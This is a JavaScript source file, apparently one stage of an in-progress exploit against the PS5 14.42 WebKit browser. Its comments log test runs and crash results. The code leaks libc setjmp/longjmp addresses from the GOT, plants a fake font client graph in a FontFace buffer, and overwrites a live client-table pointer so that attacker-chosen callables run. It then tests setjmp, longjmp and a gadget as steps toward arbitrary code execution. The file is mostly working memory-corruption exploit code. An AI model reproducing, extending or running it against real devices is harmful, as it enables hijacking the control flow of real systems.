// Probe v13: K1 trigger steps for PS5 14.42 (control, empty observer set,
// callable, setjmp, longjmp, g1). Loaded after k1-locate-v7.js, k1-diag-v9.js
// and setctx-scan-v1.js. Replaces fr_sync_cycle (captures the cycle-5 target
// FontFace) and fr_scan_got (v6 scan, then setcontext GOT scan, then
// k1_run_test). v13 adds step 4: candidate D setjmp+0x1b tested as G1.
// Run 13 (v11) control: real client table, op 7 -> 6 for 3 live clients
// (2 ops per client: loop ++ plus contains(); hypothesis supported). v11
// step 1 (stage vtable) printed K1-SYNC-1 and killed the WebProcess before
// K1-POST-1. Runs 9/10 also died with a stage copy of a client vtable. The
// PS5 WebKit 1400 source (Sony OSS, WebKit_1400.zip) matches the binary
// offsets and shows the chain contains() -> callback (fontPropertyChanged)
// -> forEach -> WeakPtr -> Function::call; the stage fake vtable is the
// likely fault (vtable CFI check, not proven). Probe v12:
//   step 0 (3c): control. One 'sa' trigger with the REAL client table, then
//     k1_cf_counts: shows the op-count steps iterateClients adds per client.
//   step 1: empty observer set. Graph with the fake client
//     weakPtrFactory.m_impl = graph+0x80 (m_ptr = fake client) so contains()
//     passes, but the observer set (client+0x58 = graph+0x70) is emptied.
//     Tests contains + fontPropertyChanged entry (cache clear, empty forEach)
//     with no callable call.
//   step 1b: callable probe. elnino wrapper: W+0 = candidate callable table
//     (VT-0x3e878, real lib vtable with slot0 = empty stub, slot2 =
//     VT-0x29a9078 thunk that calls [W+0x10]([W+8])), W+8 = argObj at
//     g+0x900, W+0x10 = real client ref. ref(argObj) moves argObj+0x10
//     0x21 -> 0x22. Runs after step 1.
//   step 2: setjmp capture. W+8 = jmp_buf at stage g+0x800 (separate from W),
//     W+0x10 = candidate setjmp. Runs if step 1b hits.
//   step 3: longjmp. Same wrapper and trigger kind as step 2, same jmp_buf.
//     Runs if step 2 gives ok=1.
//   k1_exec calls k1_do_fire at one call site for steps 1-3, so the setjmp
//   and longjmp calls use the same JS/C stack chain. Each step has a sync
//   mark before the trigger and after it; the last K1-SYNC-* or K1-POST-*
//   beacon in the host log names the step that ran.

//#region K1 test
function k1_exec() {
  const vt = fr_vt_num();
  const cand = K1_CANDIDATES[K1_CANDIDATE_INDEX];
  if (!cand) throw new Error('K1_CANDIDATE_INDEX');
  if (!fr_cf || !fr_fake_client_vt || !fr_function_ap) throw new Error('K1_STATE');
  const stageSet = font_sets[1];
  if (!stageSet) throw new Error('K1_STAGE_SET');
  if (!k1_target_face) throw new Error('K1_TARGET_MISS');

  // 1. Candidate GOT slots (libc band), read fresh.
  fr_cache.clear();
  const sjAddr = fr_read_qword(vt + GOT_BASE_DELTA + cand.setjmpSlot, 'K1-GOT-SJ');
  const ljAddr = fr_read_qword(vt + GOT_BASE_DELTA + cand.longjmpSlot, 'K1-GOT-LJ');
  const deltaLJ = ljAddr - sjAddr;
  fr_log(
    'MEASURE-K1-GOT',
    'cand=' + cand.id +
      '|setjmpSlot=0x' + cand.setjmpSlot.toString(16) +
      '|setjmp=' + hex64(sjAddr) +
      '|longjmpSlot=0x' + cand.longjmpSlot.toString(16) +
      '|longjmp=' + hex64(ljAddr) +
      '|delta=' + offhex(deltaLJ) +
      '|lib=' + (fr_is_lib_ptr(sjAddr) && fr_is_lib_ptr(ljAddr) ? 1 : 0) +
      '|cycles=' + fr_stage,
  );
  if (!fr_is_lib_ptr(sjAddr) || !fr_is_lib_ptr(ljAddr) || deltaLJ !== 0x50) throw new Error('K1_GOT_PAIR');

  // 2. Stage buffer (TTF, signature, nonce), stage FontFace, target face.
  const stageRaw = new Uint8Array(K1_STAGE_SIZE);
  const fontBinary = atob(K1_STAGE_FONT_B64);
  if (fontBinary.length === 0 || fontBinary.length > K1_STAGE_SIZE) throw new Error('K1_FIXTURE_LEN_' + fontBinary.length);
  for (let i = 0; i < fontBinary.length; i++) stageRaw[i] = fontBinary.charCodeAt(i) & 255;
  if (stageRaw[0] !== 0 || stageRaw[1] !== 1 || stageRaw[2] !== 0 || stageRaw[3] !== 0) throw new Error('K1_FIXTURE');
  const stageView = new DataView(stageRaw.buffer);
  for (let i = 0; i < K1_SIGNATURE.length; i++) stageView.setUint32(K1_STAGE_K + i * 4, K1_SIGNATURE[i] >>> 0, true);
  const nonce = (((Date.now() ^ Math.floor(Math.random() * 0x7fffffff)) >>> 0) | 1) >>> 0;
  stageView.setUint32(K1_STAGE_NONCE, nonce, true);
  const stageFace = new FontFace('p1245_stage', stageRaw.buffer, { style: 'normal', weight: '400' });
  stageSet.add(stageFace);
  if (stageSet.has(stageFace) !== true) throw new Error('K1_STAGE_SET_ADD');
  const family = 'fr_' + hex32((Date.now() >>> 0) & 0xffffffff);
  fr_cache.clear();
  fr_ctx[0].setLineDash(K1_FAKE_PROPERTIES);
  k1_target_face.family = family;
  if (String(k1_target_face.family) !== family) throw new Error('K1_TARGET_FAMILY');
  stageSet.add(k1_target_face);
  if (stageSet.has(k1_target_face) !== true) throw new Error('K1_TARGET_ADD');

  // 3. Locate the stage backing through the live CF+0x58 client table.
  const stage = k1_locate_stage();
  const seenNonce = rd_u32(fr_read_memory(stage.backing + K1_STAGE_NONCE, 4, 'K1-NONCE'), 0);
  fr_log(
    'MEASURE-K1-LOCATE',
    'table=' + hex64(stage.table) +
      '|set=' + hex64(stage.set) +
      '|face=' + hex64(stage.face) +
      '|backing=' + hex64(stage.backing) +
      '|vecSize=' + stage.vecSize +
      '|nonce=' + (seenNonce === nonce ? 1 : 0) +
      '|cycles=' + fr_stage,
  );
  if (seenNonce !== nonce) throw new Error('K1_NONCE');
  if (stageSet.delete(k1_target_face) !== true || stageSet.has(k1_target_face) !== false) throw new Error('K1_TARGET_DETACH');

  // 3b. Attribute probe (CF+0x58 is still the real table here).
  k1_attr_probe(k1_target_face);

  // 4. Fake graph at CF+0x58. The callable wrapper W, the jmp_buf and the
  // fake arg object are in the stage buffer (k1-diag-v8.js).
  const backing = stage.backing;
  const graphBase = backing + K1_STAGE_GRAPH;
  const graphPtr = graphBase + 0x3c;
  const clientsOrig = fr_read_memory(fr_cf + 0x58, 16, 'K1-CF-ORIG');
  const tableOrig = rd_u64(clientsOrig, 0);
  const opOrig = rd_u32(clientsOrig, 8);
  const maxOrig = rd_u32(clientsOrig, 12);
  if (opOrig > maxOrig) throw new Error('K1_CF_COUNTS');

  // 3c. Control: one 'sa' trigger while CF+0x58 is still the real client
  // table. k1_cf_counts shows how many op-count steps iterateClients adds for
  // the real clients (1 per client = loop ++ only; 2 per client = loop ++
  // plus a contains() check).
  const hdrOrig = fr_read_memory(tableOrig - 16, 16, 'K1-CLIENT-HDR');
  const realKey = rd_u32(hdrOrig, 4);
  const realSize = rd_u32(hdrOrig, 12);
  const ctrlErr = k1_do_fire('sa');
  const ctrlCnt = k1_cf_counts(fr_cf);
  fr_log(
    'MEASURE-K1-CTRL',
    'kind=sa|key=' + realKey +
      '|size=' + realSize +
      '|opBefore=' + opOrig +
      '|maxBefore=' + maxOrig +
      '|opAfter=' + ctrlCnt.op +
      '|maxAfter=' + ctrlCnt.max +
      '|err=' + ctrlErr +
      '|cycles=' + fr_stage,
  );

  let wired = false;
  let callOk = 0;
  let sjOk = 0;
  let sjRip = 0;
  let sjRsp = 0;
  let sjCw = 0;
  let sjMx = 0;
  let ljTried = 0;
  let g1Tried = 0;
  let g1Ok = 0;
  const restore = () => {
    fr_sync_write_pointer(fr_cf + 0x58, tableOrig, 'K1-CF-RESTORE');
    fr_sync_write_pair(fr_cf + 0x60, opOrig, maxOrig, 'K1-CF-RESTORE-COUNTS');
    fr_cache.clear();
    const back = fr_read_memory(fr_cf + 0x58, 16, 'K1-CF-RESTORED');
    const bt = rd_u64(back, 0);
    const bo = rd_u32(back, 8);
    const bm = rd_u32(back, 12);
    fr_log(
      'MEASURE-K1-RESTORE',
      'table=' + hex64(bt) +
        '|expect=' + hex64(tableOrig) +
        '|op=' + bo +
        '|max=' + bm +
        '|ok=' + (bt === tableOrig && bo === opOrig && bm === maxOrig ? 1 : 0) +
        '|cycles=' + fr_stage,
    );
  };

  try {
    fr_sync_write_pointer(fr_cf + 0x58, graphPtr, 'K1-CF-CLIENTS');
    fr_sync_write_pair(fr_cf + 0x60, opOrig, maxOrig, 'K1-CF-COUNTS');
    wired = true;
    // Self-test: P45 pair write into the stage buffer, read via stage_view.
    fr_sync_write_pair(backing + K1_STAGE_GRAPH + 0x100, 0x3b, 0x123, 'K1-WTEST');
    const wtestFrom = stageView.getUint32(K1_STAGE_GRAPH + 0x100, true);
    const wtestTo = stageView.getUint32(K1_STAGE_GRAPH + 0x104, true);
    fr_cache.clear();
    const clientsNow = fr_read_memory(fr_cf + 0x58, 16, 'K1-CF-VERIFY');
    const tableNow = rd_u64(clientsNow, 0);
    const opNow = rd_u32(clientsNow, 8);
    const maxNow = rd_u32(clientsNow, 12);
    fr_log(
      'MEASURE-K1-WIRE',
      'cf=' + hex64(fr_cf) +
        '|graph=' + hex64(graphBase) +
        '|graphPtr=' + hex64(graphPtr) +
        '|origTable=' + hex64(tableOrig) +
        '|table=' + hex64(tableNow) +
        '|op=' + opNow +
        '|max=' + maxNow +
        '|origOp=' + opOrig +
        '|origMax=' + maxOrig +
        '|wtest=' + hex32(wtestFrom) + ',' + hex32(wtestTo) +
        '|cycles=' + fr_stage,
    );
    if (wtestFrom !== 0x3b || wtestTo !== 0x123) throw new Error('K1_WTEST');
    if (tableNow !== graphPtr || opNow !== opOrig || maxNow !== maxOrig) throw new Error('K1_WIRING');

    // 5. Steps (k1-diag-v8.js). k1_do_fire is called at this one call site
    // for every step, so the setjmp and longjmp triggers share the same
    // JS/C stack chain; prepare/finish only touch the stage buffer and logs.
    const diag = k1_diag_make({ stageView, stageRaw, backing, vt, cf: fr_cf });
    const steps = [{ op: 'emptyobs', kind: 'sa' }];
    for (let si = 0; si < steps.length; si++) {
      const st = steps[si];
      diag.prepare(st);
      const err = k1_do_fire(st.kind);
      const res = diag.finish(st, err);
      if (st.op === 'emptyobs') {
        // Always continue: tests the full observer chain with the elnino
        // callable table (step 1b).
        steps.push({ op: 'callable', kind: 'sa' });
      } else if (st.op === 'callable') {
        callOk = res.ok ? 1 : 0;
        if (res.ok) {
          steps.push({ op: 'setjmp', kind: 'sa', fn: sjAddr });
        } else {
          fr_log('MEASURE-K1-SKIP', 'libc=1|reason=callable_not_ok|cycles=' + fr_stage);
        }
      } else if (st.op === 'setjmp') {
        sjOk = res.ok ? 1 : 0;
        sjRip = res.rip;
        sjRsp = res.rsp;
        sjCw = res.cw;
        sjMx = res.mx;
        if (res.ok) {
          steps.push({ op: 'longjmp', kind: 'sa', fn: ljAddr });
        } else {
          fr_log('MEASURE-K1-SKIP', 'longjmp=1|reason=setjmp_not_ok|cycles=' + fr_stage);
        }
      } else if (st.op === 'longjmp') {
        ljTried = 1;
        steps.push({ op: 'g1', kind: 'sa', fn: ljAddr, g1: sjAddr + 0x1b });
      } else if (st.op === 'g1') {
        g1Tried = 1;
        g1Ok = res.ok ? 1 : 0;
      }
    }
  } finally {
    if (wired) {
      try {
        restore();
      } catch (e) {
        fr_log('MEASURE-K1-RESTORE-ERR', String((e && e.message) || e).slice(0, 120));
      }
    }
  }
  k1_result =
    'cand=' + cand.id +
    '|callOk=' + callOk +
    '|sjAddr=' + hex64(sjAddr) +
    '|ljAddr=' + hex64(ljAddr) +
    '|sjOk=' + sjOk +
    '|rip=' + hex64(sjRip) +
    '|rsp=' + hex64(sjRsp) +
    '|cw=0x' + hex32(sjCw) +
    '|mx=0x' + hex32(sjMx) +
    '|ljTried=' + ljTried +
    '|g1Tried=' + g1Tried +
    '|g1Ok=' + g1Ok +
    '|cycles=' + fr_stage;
}

function k1_run_test() {
  try {
    k1_exec();
    fr_log('MEASURE-K1-RESULT', k1_result);
  } catch (e) {
    fr_log('MEASURE-K1-ABORT', String((e && e.message) || e).slice(0, 160));
    throw e;
  }
}
//#endregion

//#region overrides
// Capture the cycle-5 FontFace; keeps the v5 cycle body.
function fr_sync_cycle(d) {
  if (fr_stage + 1 > FR_MAX_CYCLES) throw new Error('FR_CYCLE_LIMIT');
  fr_stage++;
  const s = fr_stage;
  fr_plan[s] = d;
  const ur = 'U+' + d.from.toString(16).toUpperCase() + '-' + d.to.toString(16).toUpperCase();
  const face = new FontFace('FR' + s, 'local(serif)', { unicodeRange: ur });
  if (s === 5) k1_target_face = face;
  face.loaded;
  document.fonts.add(face);
  try {
    fr_ctx[s - 1].font = '10px FR' + s;
    fr_ctx[s - 1].measureText(String.fromCharCode(d.from));
  } catch (e) {
    fr_log('S' + s + '-X', e.name);
  }
  return s;
}

// Save v6 fr_scan_got and assign (not declare) fr_scan_got to avoid hoisting.
// The setcontext scan reuses fr_corrupted from the v6 GOT window (no new
// redirect, no cycles); its errors must not block the K1 steps.
const fr_k1_v6_scan = fr_scan_got;
fr_scan_got = function () {
  fr_k1_v6_scan();
  try {
    fr_setctx_scan(fr_vt_num());
  } catch (e) {
    fr_log('MEASURE-SC-ABORT', String((e && e.message) || e).slice(0, 140));
  }
  k1_run_test();
};
//#endregion
